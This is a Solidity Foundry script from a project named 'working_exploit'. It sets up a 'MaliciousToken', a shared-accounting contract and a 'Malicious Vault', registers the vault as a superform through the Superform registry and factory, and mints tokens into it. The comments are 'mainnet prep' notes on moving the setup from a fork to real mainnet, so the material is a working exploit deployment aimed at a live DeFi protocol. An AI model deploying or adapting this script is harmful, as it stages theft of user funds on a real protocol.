// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/*
  MAINNET PREP NOTES:

  - For mainnet, you must NOT use hardcoded test accounts or foundry cheatcodes to send transactions. Remove or replace any test keys.
  - All addresses (SUPER_REGISTRY, factories, vaults, etc.) must point to real, deployed mainnet contracts with compatible ABIs.
  - You almost certainly do NOT want to deploy new ERC20s or vaults on mainnet unless you own their addresses and their code/ABI is mainnet-ready.
  - Any use of `vm.startBroadcast(privateKey)` and related foundry facilities are for testing or mainnet-fork only, not true L1.
  - For on-chain execution, supply privateKey securely or execute transactions from your EOA wallet, not in plaintext in the script.
  - Comment out or remove sections that mint tokens to vaults or deploy new tokens unless you control those contracts.
  - All logging via `console.log` will not appear on mainnet. Use events or post-deploy inspection.

  MODIFY CONSTANTS AND ADDRESSES BELOW FOR MAINNET USE!
*/

import "forge-std/Script.sol";
import "forge-std/console.sol";
import "working_exploit/src/MaliciousToken.sol";
import "working_exploit/src/SharedAccounting.sol";
import "working_exploit/src/ERC4626CompliantVault.sol";
import "working_exploit/src/Interfaces.sol";

contract DeployMaliciousSuperformComponents is Script {
    // CHANGE these to the real deployed mainnet addresses for mainnet
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514; // must exist on mainnet

    // You may want to set these to 0 or pre-existing mainnet contract addresses for mainnet usage
    address constant MAINNET_MALICIOUS_TOKEN = address(0);           // <--- REPLACE with Deployed ERC20
    address constant MAINNET_SHARED_ACCOUNTING = address(0);         // <--- REPLACE if needed
    address constant MAINNET_ERC4626_VAULT = address(0);             // <--- REPLACE if needed

    function run() external {
        // ****** REMOVE or REPLACE this private key for mainnet. NEVER use test keys! ******
        // uint256 privateKey = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
        // address attacker = vm.addr(privateKey);

        console.log("=== MAINNET PREP: Deploying/Configuring Malicious Superform Components ===");

        // For mainnet: Comment/move out foundry broadcast code. Use your EOA or a secure deployer.
        // vm.startBroadcast(privateKey);

        // -- Step 1: Attach to deployed mainnet contracts or deploy new only if required --
        MaliciousToken token;
        SharedAccounting accounting;
        ERC4626CompliantVault vault;

        if (MAINNET_MALICIOUS_TOKEN == address(0)) {
            // Deploy new token on mainnet ONLY if needed (discouraged; likely want to use existing ERC20)
            token = new MaliciousToken();
            console.log("MaliciousToken deployed at:", address(token));
        } else {
            token = MaliciousToken(MAINNET_MALICIOUS_TOKEN);
            console.log("MaliciousToken (mainnet attach):", address(token));
        }

        if (MAINNET_SHARED_ACCOUNTING == address(0)) {
            accounting = new SharedAccounting();
            console.log("SharedAccounting deployed at:", address(accounting));
        } else {
            accounting = SharedAccounting(MAINNET_SHARED_ACCOUNTING);
            console.log("SharedAccounting (mainnet attach):", address(accounting));
        }

        if (MAINNET_ERC4626_VAULT == address(0)) {
            vault = new ERC4626CompliantVault(address(token), accounting, "Malicious Vault", "MALV");
            console.log("ERC4626CompliantVault deployed at:", address(vault));
        } else {
            vault = ERC4626CompliantVault(MAINNET_ERC4626_VAULT);
            console.log("ERC4626CompliantVault (mainnet attach):", address(vault));
        }

        // -- Step 2: Authorize vault in the accounting contract (if you deployed it) --
        try accounting.authorizeVault(address(vault)) {
            console.log("Vault authorized in accounting");
        } catch {
            console.log("Accounting: authorizeVault failed (may be already authorized or not owner)");
        }

        // -- Step 3: Get mainnet factory address from registry --
        address factory = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_FACTORY"));
        console.log("Factory address:", factory);

        // -- Step 4: Create superform (if allowed/needed). This will likely revert on mainnet if not authorized! --
        uint256 superformId;
        address superform;
        try ISuperformFactory(factory).createSuperform(1, address(vault)) returns (uint256 _superformId, address _superform) {
            superformId = _superformId;
            superform = _superform;
            console.log("Superform created!");
            console.log("Superform ID:", superformId);
            console.log("Superform address:", superform);
        } catch {
            // If already created or not allowed, log and possibly lookup instead
            console.log("Superform creation failed (may already exist or unauthorized)");
            // Optionally, lookup superform by a known ID
        }

        // -- Step 5: Configure vault with router, superpositions, and factory if not already configured --
        address router = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_ROUTER"));
        address superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPER_POSITIONS"));

        try vault.setRouter(router, superPositions, superformId) {
            console.log("Vault router and superPositions configured");
        } catch {
            console.log("Vault: setRouter failed (might already be set or not owner)");
        }
        try vault.setFactory(factory) {
            console.log("Vault factory configured");
        } catch {
            console.log("Vault: setFactory failed (might already be set or not owner)");
        }

        // -- Step 6: Fund the vault if the token contract allows minting and you control it --
        try token.mint(address(vault), 1000000 ether) {
            console.log("Vault funded with 1M tokens");
        } catch {
            console.log("Token: mint failed (not allowed or already funded)");
        }

        // vm.stopBroadcast();

        console.log("=== MAINNET PREP Complete ===");
        console.log("Token:", address(token));
        console.log("Accounting:", address(accounting));
        console.log("Vault:", address(vault));
        if (superformId != 0) {
            console.log("Superform ID:", superformId);
            console.log("Superform:", superform);
        }
    }
}